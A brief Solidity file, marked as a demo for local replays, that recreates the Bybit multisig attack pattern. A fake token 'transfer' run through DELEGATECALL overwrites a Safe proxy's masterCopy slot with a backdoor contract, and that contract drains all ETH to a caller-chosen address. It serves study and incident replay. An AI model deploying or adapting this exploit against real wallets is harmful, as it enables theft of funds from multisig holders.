// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

// DEMO ONLY: recreates the Bybit (Feb 2025) attack pattern for local replays. Never deploy to a real network.

/// @dev Signers see a token "transfer". It is DELEGATECALLed, so it runs in the Safe's storage
///      and overwrites slot 0 (the proxy's masterCopy) with the backdoor's address.
contract FakeToken {
    function transfer(address backdoor, uint256) external {
        assembly {
            sstore(0, backdoor)
        }
    }
}

/// @dev Once it is the Safe's masterCopy, every call to the Safe runs this code instead.
contract Backdoor {
    function sweepETH(address payable to) external {
        to.transfer(address(this).balance);
    }
}
